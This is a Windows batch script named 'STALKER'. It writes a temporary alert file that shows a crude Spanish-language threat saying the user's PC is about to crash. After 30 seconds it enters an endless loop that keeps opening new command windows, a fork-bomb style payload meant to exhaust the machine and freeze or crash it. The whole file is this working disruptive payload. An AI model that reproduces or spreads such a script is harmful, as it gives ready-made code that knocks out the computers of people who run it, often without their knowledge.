

@echo off
title Iniciando STALKER...
color 0f

:: 1. Crear el Script de Alerta Temporal
echo @echo off > "%temp%\alerta_stalker.bat"
echo title A L E R T A - 30 SEGUNDOS >> "%temp%\alerta_stalker.bat"
echo color 4f >> "%temp%\alerta_stalker.bat"
echo mode con: cols=70 lines=15 >> "%temp%\alerta_stalker.bat"
echo echo. >> "%temp%\alerta_stalker.bat"
echo echo ###################################################################### >> "%temp%\alerta_stalker.bat"
echo echo #                                                                    # >> "%temp%\alerta_stalker.bat"
echo echo #     aviso importante su pc va a colicionar y no podra evitarlo     # >> "%temp%\alerta_stalker.bat"
echo echo #     si ya ejecuto esto valio verga ,no hay nada que hacer ya.      # >> "%temp%\alerta_stalker.bat"
echo echo #                                                                    # >> "%temp%\alerta_stalker.bat"
echo echo ###################################################################### >> "%temp%\alerta_stalker.bat"
echo echo. >> "%temp%\alerta_stalker.bat"
echo timeout /t 30 /nobreak >nul >> "%temp%\alerta_stalker.bat"
echo exit >> "%temp%\alerta_stalker.bat"

:: 2. Ejecutar la Alerta en una Nueva Ventana
start /wait "" "%temp%\alerta_stalker.bat"

:: 3. Después de que la ventana de Alerta se cierre (30 segundos), ejecutar el código STALKER
title STALKER TE ESTA OBSERVANDO...
color 0a
echo aviso su pc va a colicionar y no podra evitarlo si ya ejecuto esto valio verga

mode con: cols=60 lines=20

:etiq
start ""
goto :etiq
             